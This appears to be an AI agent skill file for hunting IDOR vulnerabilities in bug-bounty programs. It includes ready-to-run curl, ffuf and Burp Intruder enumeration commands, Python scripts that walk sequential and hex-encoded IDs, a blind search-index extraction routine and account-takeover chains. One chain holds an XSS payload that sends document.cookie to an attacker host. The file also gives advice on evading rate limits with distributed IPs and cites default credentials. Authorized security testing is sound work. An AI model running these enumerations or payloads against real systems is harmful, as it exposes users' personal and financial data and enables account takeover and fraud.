---
name: hunt-idor
description: Hunting skill for idor vulnerabilities. Built from public bug bounty reports plus disclosed 2025-2026 cases (McHire/Paradox, Carlsberg, Zimbra EWS, search-index oracles). Use when hunting idor on any target.
sources: github, hackerone_public, disclosed_2025_2026
report_count: 41
---

## Crown Jewel Targets

**Why IDOR pays big:**
- Direct access to other users' data without authentication bypass — clear, demonstrable impact
- Chains easily with privilege escalation, financial fraud, and account takeover
- Affects virtually every application with user-owned resources

**Highest-value asset types (by payout potential):**

| Asset Type | Why It Pays |
|---|---|
| Financial documents / billing APIs | PII + financial data exposure (Shopify, Uber, PayPal) |
| Private repositories / source code | IP theft, critical data loss (GitHub) |
| User messages / DMs | Privacy violation at scale (Reddit) |
| Account management endpoints | User addition, deletion, privilege escalation (PayPal, Mozilla) |
| Business/org administration | Cross-tenant escalation, employee PII (Uber) |
| Content moderation/admin actions | Operational sabotage (Reddit mod logs) |
| Recruitment / lead / applicant records | Mass PII at consumer scale, often sequential IDs (McHire/Paradox) |
| Event / physical-token media galleries | Photos, full names, consumer PII behind weak bearer IDs (Carlsberg) |

**Programs that pay most for IDOR:**
- Platforms with multi-tenancy (SaaS, B2B tools)
- Fintech and payment processors
- Social platforms with private content
- Developer tools with org/repo isolation

---

## Attack Surface Signals

**URL patterns that scream IDOR:**
```
/api/v1/users/{id}/
/api/v*/orders/{order_id}
/invoices/download?id=
/reports/{uuid}/
/messages/{thread_id}
/admin/orgs/{org_id}/members
/migration/{migration_id}/files
/graphql (query params with IDs)
/api/business/{business_id}/
/vouchers/{voucher_id}/policy
/api/lead/{numeric_id}            # applicant/lead records
/download.php?id=<int>            # file-hosting panels, metadata in one table
/view.php?username=<u>&file=<f>   # two-param download handlers (error oracle)
/chat.php?chat_users[0]=&chat_users[1]=  # composite / multi-ID references
```

**Response header signals:**
- `Content-Type: application/json` on endpoints accepting raw IDs
- No `X-Frame-Options` or CORS misconfigs paired with ID params
- `Authorization: Bearer` tokens that are user-scoped but hit org-level resources

**JavaScript source patterns:**
```javascript
// Look for hardcoded or interpolated IDs in JS
fetch(`/api/v1/users/${userId}/profile`)
axios.get('/invoices/' + invoiceId)
graphql query { billingDocument(id: $docId) }
// Redux/state stores exposing foreign IDs
state.currentUser.organizationId
```

**Tech stack signals:**
- GraphQL endpoints (query-based IDORs are often missed)
- REST APIs with sequential integer IDs (most vulnerable)
- UUIDs that are predictable or leaked in other responses
- Multi-tenant SaaS apps with `org_id`, `account_id`, `business_id` params
- Mobile apps (Burp the APK — mobile APIs often skip authorization checks)

**Non-obvious reference types (don't stop at REST/GraphQL integer IDs):**
- **gRPC / protobuf** — IDs live in binary messages. Enumerate methods with `grpcurl`, fetch `.proto` if server reflection is on, and confirm authz is re-checked on every method.
- **Cloud presigned URLs (S3 / GCS / Azure)** — a presigned URL *is* a direct object reference. Tamper the object `Key=`/path, the query params, or `X-Amz-*` credentials; test cross-tenant replay and whether the backend re-validates ownership on GET.
- **Observability traces (Jaeger / Zipkin / OpenTelemetry)** — `/api/v2/traces`, `/v1/traces` span attributes routinely leak user/org IDs. Harvest them, then replay against protected APIs.
- **Policy-engine endpoints (OPA / Cedar)** — when authz is delegated to `POST /v1/data/.../allow`, fuzz the policy-input JSON directly for a missing owner/tenant check.
- **WebSocket / Socket.io rooms** — room IDs are object references: `/socket.io/?room={id}`, `/api/rooms/{id}/join`.
- **Mobile deep links & intent filters** that carry object IDs — try cross-app invocation.
- **Composite IDs that also select the authorization identity** — one client-controlled ID encodes *both* an owner and an object (e.g. Zimbra EWS `FindItem`). The owner component can select the mailbox/context the server then authorizes *as*. See "Composite & Identity-Selecting References" below — compare caller and object-owner separately with two accounts.
- **Physical-token / scanned IDs used as bearer tokens** — QR codes on wristbands/badges, NFC tags, printed short codes. If scanning the code is the *only* thing gating the media/record (no session binding, no per-user authz), the ID is a weak bearer token. Cosmetic encoding (ASCII→hex, Base64) adds no entropy — it stays enumerable. See the Carlsberg case under Real Impact Examples.

---

## Step-by-Step Hunting Methodology

1. **Map all object references in the application**
   - Browse every feature authenticated as User A
   - Capture all requests in Burp Suite
   - Filter for requests containing: `id=`, `_id=`, `uuid=`, `/v1/{noun}/{id}`, query params with numeric/UUID values
   - Note IDs in path, query, JSON body, **and headers/cookies** (`X-Client-ID: 4711`)
   - Explore hidden or alternate flows (e.g. a "team members" link on login pages) that expose extra APIs

2. **Enumerate ID types**
   - Sequential integers → enumerate ±1, ±100 (if your ID is `64185742`, then `64185741` almost certainly exists)
   - UUIDs → check if they appear in other responses or JS files
   - Hashed IDs → check if leaked in public endpoints, metadata, or GraphQL introspection
   - Encoded IDs → decode (hex/Base64) and test the plaintext space; encoding is not entropy

3. **Create two separate accounts (same privilege level)**
   - User A: resource owner
   - User B: attacker account
   - Log all IDs belonging to User A while authenticated as User A

4. **Replay User A's resource IDs as User B**
   - Replace session cookie/token with User B's credentials
   - Send identical requests referencing User A's object IDs
   - Keep the same valid session and change *only* the ID — the absence of an authorization error is itself the IDOR signal
   - Test ALL HTTP verbs: GET, POST, PUT, PATCH, DELETE on each endpoint

5. **Test cross-tenant/cross-org scenarios**
   - Create accounts in separate organizations/businesses
   - Test if Org B's session can reference Org A's IDs
   - Pay special attention to admin/management endpoints

6. **Test GraphQL specifically**
   - Run introspection: `{ __schema { queryType { fields { name } } } }`
   - For every query/mutation taking an `id` argument, substitute another user's ID
   - Test both queries (read) and mutations (write/delete)

7. **Test write/destructive operations, not just reads**
   - Can User B DELETE User A's resources?
   - Can User B MODIFY User A's content?
   - Can User B ADD themselves to User A's account?

8. **Chain IDORs together**
   - Use one IDOR's leaked data (org IDs, user IDs) to fuel the next
   - IDOR → leaked ID → second IDOR → privilege escalation

9. **Test state-changing edge cases**
   - Expired tokens/invites that can still be accepted
   - Race conditions on resource IDs
   - Indirect references: `?sort=id` or `?filter[user_id]=`

10. **Document the exact differential**
    - Confirm User B has NO legitimate access to User A's resource
    - Screenshot/log the 200 OK vs expected 403/404

---

## Payload & Detection Patterns

**Basic IDOR test with curl (swap cookie/token):**
```bash
# Get User A's resource ID while authenticated as A
curl -s -H "Cookie: session=USER_A_SESSION" \
  https://target.com/api/v1/invoices/12345

# Replay with User B's session
curl -s -H "Cookie: session=USER_B_SESSION" \
  https://target.com/api/v1/invoices/12345

# Success = 200 OK with User A's data
```

**Quick manual tamper (Burp Repeater) on a write endpoint:**
```http
PUT /api/lead/cem-xhr HTTP/1.1
Host: www.example.com
Cookie: auth=eyJhbGciOiJIUzI1NiJ9...
Content-Type: application/json

{"lead_id":64185741}
```

**Automated sequential enumeration (curl loop, keep the valid session):**
```bash
# Decrement from a known ID; print a field that only appears on a real hit
for id in $(seq 64185742 64185700); do
  curl -s -X PUT 'https://www.example.com/api/lead/cem-xhr' \
       -H 'Content-Type: application/json' \
       -H "Cookie: auth=$TOKEN" \
       -d '{"lead_id":'"$id"'}' | jq -e '.email' && echo "Hit $id";
done
```

**GraphQL IDOR test:**
```bash
curl -s -X POST https://target.com/graphql \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ billingDocument(id: \"USER_A_DOC_ID\") { id amount pdfUrl } }"}'
```

**Enumerate sequential IDs with ffuf:**
```bash
ffuf -u "https://target.com/api/v1/orders/FUZZ" \
  -w ids.txt \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -mc 200 \
  -o idor_results.json
```

**Predictable download-ID enumeration (authenticated file panels):**
File-hosting panels often keep every user's metadata in one `files` table and expose `/download.php?id=<int>` that checks only whether the ID *exists*, not whether it belongs to the caller. Walk the integer space with a valid session cookie to steal other tenants' backups / configs / signing keys:
```bash
ffuf -u 'http://target/download.php?id=FUZZ' \
  -H "Cookie: PHPSESSID=<session>" \
  -w <(seq 0 6000) \
  -fr 'File Not Found' \       # suppress 404-style templates, keep real hits only
  -o hits.json
jq -r '.results[].url' hits.json   # surviving IDs → company backups, keys
```
Same workflow runs in Burp Intruder or a curl loop — just stay authenticated while incrementing.

**Combinatorial enumeration (multiple object IDs, e.g. chat threads):**
Some IDORs accept more than one object ID (a thread keyed on two user IDs). If the app only checks that you're logged in, fuzz both IDs with your session held constant:
```bash
ffuf -u 'http://target/chat.php?chat_users[0]=NUM1&chat_users[1]=NUM2' \
  -w <(seq 1 62):NUM1 -w <(seq 1 62):NUM2 \
  -H 'Cookie: PHPSESSID=<session>' \
  -ac -o chats.json -of json
# Drop symmetric duplicates (A,B)==(B,A); keep unique pairs
jq -r '.results[] | select((.input.NUM1|tonumber) < (.input.NUM2|tonumber)) | .url' chats.json
```

**Error-response oracle for user/file enumeration:**
When a handler takes both a username and a filename (`/view.php?username=<u>&file=<f>`), subtle error differences create an oracle — e.g. unknown user → "User not found"; valid user, wrong file → "File does not exist" (sometimes with a file listing); wrong extension → validation error. Fuzz the username with a harmless fixed filename, filter on the "not found" string to surface valid users, then request their files directly:
```bash
ffuf -u 'http://target/view.php?username=FUZZ&file=test.doc' \
  -b 'PHPSESSID=<session-cookie>' \
  -w /opt/SecLists/Usernames/Names/names.txt \
  -fr 'User not found'
# then: /view.php?username=amanda&file=privacy.odt  -> other users' documents / leaked creds
```

**Generate sequential ID wordlist:**
```python
# Generate IDs around a known value
known_id = 48291
with open("ids.txt", "w") as f:
    for i in range(known_id - 500, known_id + 500):
        f.write(str(i) + "\n")
```

**Burp Intruder payload for IDOR scanning:**
```
GET /api/messages/§12345§ HTTP/1.1
Host: target.com
Authorization: Bearer USER_B_TOKEN

# Mark §12345§ as injection point
# Use numeric sequential payload: 12000-13000
# Filter responses by length difference or status 200
```

**Encoded-ID enumeration (encoding is not entropy):**
```python
# Short IDs behind cosmetic ASCII->hex encoding stay enumerable (Carlsberg pattern)
import requests
def to_hex(s): return ''.join(f"{ord(c):02x}" for c in s)

for band_id in ["C-285-100", "T-544-492"]:
    hex_id = to_hex(band_id)
    r = requests.get("https://target/memories/api", params={"id": hex_id})
    if r.ok and "media" in r.text:
        print(band_id, "->", r.json())
```

**JavaScript scraping for leaked IDs:**
```bash
# Find IDs in JS bundles
curl -s https://target.com/static/app.js | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u

# Find object references in API responses
curl -s -H "Cookie: session=USER_A" \
  https://target.com/api/v1/dashboard | python3 -m json.tool | grep -i "_id"
```

**Grep patterns for source code review:**
```bash
# Missing authorization checks in common frameworks
grep -r "findById\|findOne\|getById" --include="*.js" .
grep -r "params\[:id\]\|params\['id'\]" --include="*.rb" .
grep -r "request\.args\.get\('id'\)" --include="*.py" .

# Look for direct ORM queries without user scoping
grep -r "Model\.find(params" --include="*.js" .
# vs secure pattern: Model.find({ id: params.id, userId: req.user.id })
```

**IDOR via HTTP method tampering:**
```bash
# Try undocumented methods
for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  echo "=== $method ==="
  curl -s -X $method \
    -H "Authorization: Bearer USER_B_TOKEN" \
    https://target.com/api/v1/users/USER_A_ID/profile
done
```

---

## Parameter Manipulation Repertoire

When a plain `id=1 → id=2` swap returns 403/404, run the full repertoire before concluding the endpoint is safe:

| Technique | Example |
|---|---|
| Add a missing ID param | `GET /api/messages` → `GET /api/messages?user_id=<victim_uuid>` (infer the name from other requests, or discover with Arjun) |
| Array wrap | `{"id":19}` → `{"id":[19]}` |
| Nested-object wrap | `{"id":111}` → `{"id":{"id":111}}` |
| Duplicate keys (JSON HPP) | `{"user_id":"attacker","user_id":"victim"}` — parser picks last/first |
| File-type suffix | `/resource/123` → `/resource/123.json` / `.xml` / `.config` (Rails/Ruby routers differ by extension) |
| Wildcard | `GET /api/users/*` (rare, cheap to try) |
| Type swap | `account_id=<UUID>` → `account_id=123` and vice-versa |
| Param-name swap | `album_id` → `account_id`; `userId` / `user_id` / `uid` / `account` |
| JSON Patch / Merge Patch | fuzz RFC 6902 / RFC 7386 bodies for cross-user writes |
| JWT / signed-cookie claims | tamper `sub`, `org_id`, `tenant_id` — the server may trust them without re-authorizing |

## Blind & Side-Channel Detection

A 403/404 is not always a dead end — the resource may still exist and leak through a side channel:

- **Comparative response analysis** — diff status, body length and timing across three cases: a valid ID you own, a foreign ID, and a non-existent ID. A foreign ID that returns 403 where a non-existent one returns 404 confirms the resource exists (a resource-enumeration leak worth its own finding, even without the data).
- **Error-message oracle** — endpoints that take a user/file/tenant parameter often emit *different* errors for "unknown principal" vs "known principal, wrong object" vs "bad format". Each distinction is a boolean oracle; calibrate it with one known-good and one known-bad value, then fuzz. (See the `view.php` username-enum payload above.)
- **Cache / ETag probing** — `If-None-Match` and CDN cache keys can return `304` or a cache hit for a private resource you cannot read directly, confirming existence and sometimes serving stale private content.
- **Out-of-band** — inject a collaborator URL into a modifiable reference (webhook target, avatar/export URL) and watch for the callback when the victim's context processes it.
- **Auth-diff automation** — Burp **Autorize** / **AuthMatrix** replay every captured request under User B's session and flag the ones that don't drop to 403. Fastest sweep for a large app.

---

## Composite & Identity-Selecting References

Most IDOR is "the lookup forgot to filter by owner." A deeper class exists: **one client-controlled ID encodes both an owner and an object, and the owner component selects the identity the server authorizes *as*.** The missing check isn't at object lookup — it's that the owner slice re-points the operation's security context.

**Canonical shape — Zimbra EWS `FindItem`:** the request carries a composite reference whose owner component picks a mailbox. That selected mailbox can *become* the context identity, so downstream checks treat the access as coming from the mailbox owner rather than from the authenticated caller. The caller needs EWS enabled; the target does not.

**How to test (two authorized accounts):**
- Compare the **caller** and the **object owner** as two independent variables — never collapse them. Hold the caller's session fixed and vary only the owner slice of the composite ID.
- Look for any API where an ID embeds `owner:object`, `mailbox/itemid`, `tenant.object`, a base64 `type:owner:id`, or a GID that resolves to a principal.
- Confirm whether the operation's logged/returned identity follows the *ID's owner* or the *session*. If it follows the ID, downstream authz is evaluated as the wrong principal → cross-tenant read/write.
- This is "API identity-context confusion" — file it as a distinct bug class, not a plain ownership-check miss; the remediation (re-derive the acting principal from the session, never from the ID) is different and worth stating.

**GraphQL/Relay variant:** `node(id:"<victim_gid>")` where the top-level resolver auths the requester but the *resolved* object's nested relations re-use the object's context (see Chain 3).

---

## Search-Index Authorization Bypass (Blind Substring Oracle)

Search, autocomplete, filtering and analytics usually run off a **secondary index**. A common flaw: a restricted field is stripped from *display/serialization* but still **participates in query evaluation**. A low-privileged user can't read the field, but can make its contents decide whether a result matches — turning search into a blind substring oracle.

**Setup (admin vs deliberately restricted account):**
- Pick one object the restricted user *can* see, whose hidden field value is known via an admin session (for calibration).
- Pin the query to that single object with the most precise tenant/workspace + object filters available, so the object's presence/absence is a clean membership test for attacker-controlled text in its indexed field.
- Lucene-style example:
```http
GET /api/search?query={candidate}%20AND%20((workspaceId=1%20AND%20ITEM_DETAILS:ITEM_ID=23)) HTTP/2
Cookie: session={low_privilege_session}
```
- Calibrate with known positives and negatives. A clean signal: target present → `200`, absent → `204`. Result count, body length, error state, or stable timing differences give the same boolean. **Keep the object filter fixed** or unrelated documents cause false positives.

**Bidirectional extraction** — a substring oracle doesn't anchor position: any character *anywhere* in the hidden value matches. Seed with a distinctive marker (`@` for an email, `://` for a URL), extend left until nothing matches, then extend right:
```python
def extend(seed, left):
    while True:
        hits = []
        for char in alphabet:
            trial = char + seed if left else seed + char
            if oracle(trial):
                hits.append(trial)
        if not hits:
            return seed
        if len(hits) > 1:
            return backtrack(hits, left)   # branch: multiple fields / repeats
        seed = hits[0]

value = extend(extend(seed, left=True), left=False)
```
Don't blindly keep the first successful extension — multiple hidden fields, repeated substrings, or several values containing the seed create valid branches. Keep and backtrack them, or validate with contextual markers. Infer the alphabet from the data type, and probe how the search parser treats case, punctuation, token boundaries, escapes, wildcards and reserved query characters.

**Remediation to cite:** apply object- and field-level authz *before* query evaluation — build permission-aware index documents or restrict queried fields to those visible to the principal, validate tenant/object filters, and rebuild indices after removing sensitive fields. Normalising `200`/`204` only hides the signal; it doesn't fix the authz defect. Detection: alert on a fixed object filter combined with many overlapping one-character query extensions, and rate-limit that query shape.

---

## Common Root Causes

1. **Missing ownership check in ORM queries**
   ```javascript
   // VULNERABLE: fetches any record
   const invoice = await Invoice.findById(req.params.id);

   // SECURE: scopes to authenticated user
   const invoice = await Invoice.findOne({ _id: req.params.id, userId: req.user.id });
   ```

2. **Authorization at the route level, not object level**
   - Developer checks "is user logged in?" but not "does this user own this object?"
   - Middleware confirms authentication; individual handlers skip ownership validation

3. **Trusting client-supplied IDs in request bodies**
   - Mobile apps or SPAs send `org_id` in POST body; server uses it directly without verifying caller belongs to that org

4. **GraphQL resolvers without field-level authorization**
   - Query resolvers fetch by ID from database without checking if the requesting user has permission
   - Especially common when resolvers are auto-generated from schema

5. **Inconsistent authorization across HTTP verbs**
   - GET endpoint is protected; POST/DELETE on same resource path is not
   - Common in APIs built incrementally by different developers

6. **Indirect references exposed via related objects**
   - Object A (accessible) contains a reference to Object B (should be private)
   - Developer only protects direct access to B, not indirect references through A

7. **Race conditions and state-based IDORs**
   - Authorization checked at creation time, not at access time
   - Invites/tokens remain valid after the granting permission is revoked

8. **Multi-tenant isolation failures**
   - Developers implement per-user access control but forget cross-org boundaries
   - `user_id` check present; `org_id` / `tenant_id` check absent

9. **Composite ID selects the authorization identity**
   - An owner slice of a client-controlled ID re-points the operation's security context (Zimbra EWS pattern); authz is evaluated as the ID's owner, not the caller

10. **Secondary index evaluates fields it won't display**
    - Restricted fields stripped from output but still searchable → blind substring oracle

11. **Client-supplied/scanned ID treated as a bearer token**
    - No session binding; knowing the (often short, cosmetically encoded) ID is sufficient authorization

---

## Bypass Techniques

**Defense: UUIDs instead of sequential integers**
- Bypass: UUIDs often leak in other API responses, notification emails, webhooks, GraphQL queries, or JS source
- Technique: Harvest UUIDs from accessible endpoints, then replay against restricted ones

**Defense: Indirect/hashed object references**
- Bypass: Decode the hash (often base64 or simple obfuscation), or find the original ID in another response
- Technique: `echo "dXNlcl8xMjM0NQ==" | base64 -d` → `user_12345`

**Defense: Cosmetic encoding of short IDs (hex / Base64 on a QR/NFC/printed code)**
- Bypass: Encoding adds no entropy. Decode to the plaintext scheme (e.g. `C-285-100`), estimate the keyspace, and enumerate online. A short ID stays a weak bearer token no matter how it's encoded.
- Technique: Burp Intruder with a payload-processing rule (prefix/suffix + ASCII-hex encode) or the `to_hex` loop above

**Defense: Short-lived tokens per resource**
- Bypass: Tokens sometimes reusable across users if server only validates token format, not binding
- Technique: Use your own token to access another user's resource ID

**Defense: Rate limiting on enumeration**
- Bypass: Slow enumeration (1 req/5s), use distributed IPs, or exploit non-enumeration IDORs (you already know the target's ID from another leak). **Verify the control actually exists** — re-run the identical Intruder/ffuf config after a vendor claims rate limiting; an unchanged throughput and hit-rate proves it's absent or ineffective (document this as part of the finding).

**Defense: Checking `user_id` in WHERE clause**
- Bypass: Check if the same endpoint exists at a different API version (`/v1/` vs `/v2/`) — authorization logic is often version-specific
- Technique: Check JS bundles for older API version calls

**Defense: CORS restrictions**
- Bypass: IDOR doesn't require cross-origin exploitation — you're testing API endpoints directly with your own session

**Defense: "Opaque" references via server-side sessions**
- Bypass: Look for any endpoint that *returns* the internal ID, then use it elsewhere; APIs often expose IDs in `Location` headers, error messages, or metadata

**Defense: Parameter filtering/WAF on common patterns**
- Bypass: Try nested JSON `{"data": {"id": "VICTIM_ID"}}`, HTTP parameter pollution `?id=own_id&id=victim_id`, or parameter name variations `user_id`, `userId`, `uid`, `account`

---

## High-Value Endpoint Patterns

Beyond generic `/users/{id}`, these endpoint classes turn an IDOR Critical and are frequently under-protected:

- **Auth / MFA** — `/api/users/{id}/backup-codes`, `/api/users/{id}/totp-secret`, `/api/users/{id}/disable-2fa`, `/api/users/{id}/sessions`. Reading or resetting any of these → ATO.
- **OAuth / OIDC** — `state`/`code` tampering on `/oauth/authorize`, token endpoints accepting another user's authorization code, PKCE `code_verifier` reuse.
- **Notifications / webhooks** — `/api/notifications/settings/{user_id}`, `/api/webhooks/{id}/config` (cross-tenant config read/write), notification-history reads.
- **Real-time / collaboration** — `/api/rooms/{id}/join`, `/api/live-sessions/{id}`, `/api/collaborative-docs/{id}`, Socket.io room IDs as direct references.
- **Financial** — treat seemingly read-only objects as writable: `PUT`/`PATCH`/`DELETE` to change prices or order details, or trigger refunds (see Chain 6).
- **Lead / applicant / CRM records** — `/api/lead/{id}`, `/api/applicants/{id}`. Sequential IDs + consumer scale = mass-PII IDOR, often paired with default/weak admin creds on a test tenant (McHire pattern).

---

## Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   Be specific: "Attacker with a valid account can send a GET request to `/api/v1/invoices/{victim_invoice_id}` and receive the victim's full billing document including name, address, and payment amount — without any relationship to that account."

2. **What does the victim LOSE?**
   Map to CIA triad: confidentiality (data exposed), integrity (data modified), or availability (data deleted). "Victim loses confidentiality of private financial records" or "Victim's content is deleted by a third party" — vague answers fail.

3. **Can it be reproduced in 10 minutes from scratch?**
   - Two fresh accounts created ✓
   - Exact HTTP request documented with victim's ID ✓
   - 200 OK response showing victim's data (or confirmed state change) ✓
   - No reliance on pre-existing state or timing ✓

   If you can't demo it reproducibly, do not file the report.

---

## Real Impact Examples

**Scenario 1: Financial Data Exposure + Cross-Account Billing Fraud (Uber-style)**
An attacker discovers two related IDORs: one allows reading any organization's voucher policy configuration (exposing org IDs, employee email lists, and payment methods), and a second allows modifying voucher policies using those leaked IDs. Chained together, this enables the attacker to redirect charges to an arbitrary business account, expose employee PII across organizations, and take over invitation links — all without any elevated privileges beyond a basic user account. Impact: financial fraud + mass PII exposure across the B2B platform.

**Scenario 2: Private Repository Read via IDOR on Migration Endpoint (GitHub-style)**
A migration feature allows users to upload files to a migration job. The `migration_id` parameter is not validated against the authenticated user's ownership. An attacker creates their own migration, observes the ID format, and substitutes another user's private migration ID — gaining read access to source code files from private repositories they have no access to. Impact: complete confidentiality bypass for private intellectual property.

**Scenario 3: Account Takeover Chain via Message IDOR (Reddit-style)**
An attacker accesses another user's private message threads by substituting their `thread_id` in a messaging API endpoint. The response includes message content, metadata, and — critically — session or verification tokens sent via internal messages. The attacker leverages the token found in the messages to perform account recovery steps, escalating a read-only IDOR into full account takeover. Impact: complete account compromise of targeted users at scale.

**Scenario 4: Recruitment-Platform Mass PII via Sequential Lead ID (McHire / Paradox.ai, 2025)**
On the McHire hiring portal (powered by Paradox.ai), `PUT /api/lead/cem-xhr` accepted a body `{"lead_id": N}` where `N` was a sequential 8-digit integer, authorized only by *any* restaurant test account's session cookie. Decrementing `lead_id` returned arbitrary applicants' full PII (name, email, phone, address, job preferences) plus a consumer JWT enabling session hijacking. The range `1 – 64,185,742` implied ~64 million records exposed. Access to the test tenant came from default admin credentials (`123456:123456`), compounding a simple IDOR into a company-wide critical leak. Lessons: object-level authz was absent on a write endpoint; sequential IDs made the whole dataset walkable; a default-cred test tenant handed over the starting session.

**Scenario 5: Physical-Token Media Gallery via Weak Bearer ID (Carlsberg, 2025–2026)**
Exhibition visitors got wristbands with a QR code; scanning `/memories/` made the browser read the printed ID, convert it to hex, and call a `cloudfunctions.net` backend to fetch stored media (photos/videos + names). There was **no session binding or user auth** — knowing the ID was the authorization. IDs followed a short format like `C-285-100` → ASCII-hex `432d3238352d313030`, a keyspace around ~26 million, trivial to walk online. Burp Intruder (Cluster Bomb over letter+digits, payload-processing rule to ASCII-hex encode, grep-match on media/JSON markers) hit ~139 req/s; a ~1,000,000-ID sample already surfaced ~500 valid wristbands (videos + full names). After the vendor claimed rate limiting, re-running the identical config showed unchanged throughput and hit-rate — the control was absent/ineffective. Lesson: cosmetic encoding is not entropy; short client-supplied IDs with no per-user authz are enumerable bearer tokens, and an announced "rate limit" must be verified, not trusted.

---

## Chains & Compositions (Senior Hunting)

Standalone IDOR gets paid at Low-Medium for cross-tenant *read*. The real money is in chaining IDOR to a *state-change* primitive that doesn't normally permit cross-tenant action — turning "I can see victim's data" into "I own victim's account". The six chains below are the highest-paying IDOR compositions on modern bug-bounty programs.

### Chain 1 — IDOR on `/api/users/{id}/email` + Missing Re-Auth → Password Reset → ATO

- **A.** Confirm IDOR on the email-change endpoint — request `PUT /api/users/{victim_id}/email {"email":"attacker@evil"}` from attacker's session; server changes the victim's email without ownership check.
- **B.** Hit the password-reset flow on the victim's account — server emails reset link to the **new** email (attacker's).
- **C.** Open reset link, set new password, log in as victim.
- **Impact:** Silent ATO — victim sees no email change notification because the change happens via API not via the user-facing "change email" UI which has its own audit log.
- **Real shape:** Classic ATO pattern across many SaaS bug-bounty disclosures 2018-2024. Cross-refs `hunt-ato` Path 2 (email change without re-auth).

### Chain 2 — IDOR on File-Download + Filename-Controlled `Content-Disposition` → Reflected-XSS-Via-Download → Session Theft

- **A.** IDOR on `/api/files/{id}/download` returns any user's file given the ID.
- **B.** The download endpoint sets `Content-Disposition: attachment; filename="<user-supplied-filename>"` without sanitising newlines or quotes — attacker uploads a file with filename `"; <script>fetch('https://attacker/x?c='+document.cookie)</script>; foo.txt`.
- **C.** Victim navigates to download → browser interprets the injected script in the response header context as HTML → JS runs same-origin → cookie/token exfil.
- **Impact:** ATO via IDOR + filename-controlled response header — neither primitive alone is critical; the chain is.
- **Real shape:** Multiple disclosed cases involving Office 365 SharePoint download endpoints, GitLab attachment downloads, SaaS export endpoints. Pairs with `hunt-xss` Chain 1 (response-header XSS class).

### Chain 3 — IDOR via GraphQL `node(id:)` GID + Relay Relation Traversal → Cross-Tenant Mass Data Extraction

- **A.** Target uses GraphQL with Relay-style global IDs (`gid://shopify/Customer/<n>` or base64-encoded `type:id` patterns).
- **B.** `node(id:"<victim_gid>") { ... on Customer { email orders { totalPrice paymentMethods { cardLast4 } } } }` — the top-level `node()` resolver auths the requester, but nested relations don't re-check ownership against the resolved Customer.
- **C.** Iterate IDs (decoding base64 to extract numeric, incrementing) to exfil emails, order totals, payment methods across the entire customer base.
- **Impact:** Mass cross-tenant PII / financial data extraction. Single bug, full database.
- **Real shape:** Shopify Billing IDOR H1 #2207248 ($5,000); HackerOne PolicyPageAssetGroup IDOR H1 #1618347 ($25,000). Cross-refs `hunt-graphql` Disclosed Report Citation #5 and #2.

### Chain 4 — IDOR on `/api/teams/{id}/members` + Mass-Assignment in Body → Role Escalation on Victim Team

- **A.** Standard horizontal IDOR — `POST /api/teams/{victim_team_id}/members {"email":"attacker@evil"}` adds attacker as a normal member without ownership check.
- **B.** The body accepts additional fields the API didn't filter: `{"email":"attacker@evil", "role":"OWNER", "permissions":["*"]}` — mass assignment leaks into the role field.
- **C.** Attacker is added to the victim team as OWNER. Now has full admin access to the victim team's resources and can remove the real owners.
- **Impact:** Cross-tenant privilege escalation via IDOR + mass assignment. The single most efficient takeover chain on SaaS team-management APIs.
- **Real shape:** Shopify undocumented `fileCopy` mutation H1 #981472 (2020, $2,000); Stripe `UpdateAtlasApplicationPerson` cross-tenant mutation H1 #1066203 (2020). Cross-refs `hunt-graphql` Disclosed Report Citation #7 and #8; pairs with `hunt-api-misconfig` Mass Assignment section.

### Chain 5 — Soft-Delete IDOR + Post-Removal Token Validity → Persistent Cross-Tenant Access

- **A.** Identify the "remove member" endpoint that flips an `active=false` flag but doesn't invalidate the session/PAT.
- **B.** Log in as the to-be-removed user; capture session cookie or PAT.
- **C.** Have the org admin remove the user via the normal flow. Wait. Re-issue API calls using the captured token — IDOR is now *temporal* (the user no longer has permission per the policy table, but the cached auth context still passes).
- **Impact:** Weeks of post-termination cross-tenant access; GDPR/CCPA breach exposure; potential extortion leverage.
- **Real shape:** Shopify removed-staff persistence class (2022). Cross-refs `hunt-misc` Chain 1 — same root cause shape, different starting primitive.

### Chain 6 — Double-IDOR (`/users/{id}/orders → /orders/{order_id}/refund`) → Financial Impact on Victim Merchant

- **A.** First IDOR: `GET /api/users/{victim_id}/orders` returns the victim's order list without ownership check — yields legitimate `order_id` values.
- **B.** Second IDOR: `POST /api/orders/{order_id}/refund` issues refunds without checking that the requester owns the merchant/order.
- **C.** Trigger refund on each of the victim merchant's recent orders. Money moves from merchant to customer (who is also attacker-controlled).
- **Impact:** Direct financial loss to the victim merchant. Mass-exploitable across the platform's merchant base.
- **Real shape:** Multiple disclosed e-commerce platform IDOR chains 2019-2023. Cross-refs `hunt-business-logic` Chain (financial impact via state-machine confusion).

### Operator-level pattern

When you confirm a read-IDOR at A, immediately ask: *what state-change accepts the same ID and might also be IDOR'd?* The chain is usually one of: (1) password reset / email change at terminal step → ATO; (2) refund / withdraw / transfer → financial; (3) role-change / membership-add → privilege escalation. If your read-IDOR doesn't compose to one of those, the standalone payout is what you get. Hunt for both halves — the second is often easier to find because it shares the same auth bug class as the first.

Cross-references:
- `hunt-ato` — Chain 1, 5
- `hunt-xss` — Chain 2
- `hunt-graphql` — Chains 3, 4
- `hunt-misc` — Chain 5
- `hunt-business-logic` — Chain 6

---

## Second-Order & Related Auth-State Flaws

Not every "unauthorized access" is a direct reference you tampered with. Keep these adjacent classes separate in the report — the root cause and fix differ:

- **Session-held authorization state** — access is gated by a verification flag another workflow left in the session, not by the ID you sent. This is a second-order auth-state flaw, not object-reference tampering. (Cross-ref: `hunt-ato` / "authorization state reuse".)
- **Stale authorization after role/membership change** — a check that stays valid after a role switch or team removal (Chain 5, and the Carlsberg/removed-staff shape). Root cause: cached auth context, not a reference. (Cross-ref: `hunt-misc`.)

If access depends on *state* rather than on the *reference* you altered, classify it as one of these, not as IDOR — triagers reward the correct root-cause framing.

---

## Tooling & Automation

- **Auth-diff** — Burp **Autorize** / **AuthMatrix** replay each request across roles and flag the missing 403s; the fastest way to sweep a whole app for horizontal and vertical IDOR.
- **Parameter discovery** — **Arjun** / **Parameth** surface hidden ID params to add to requests that don't carry one.
- **Endpoint discovery** — **Kiterunner** finds IDOR-prone routes not in the UI; always test the older API versions it surfaces (`/v1/` is often weaker than `/v3/`).
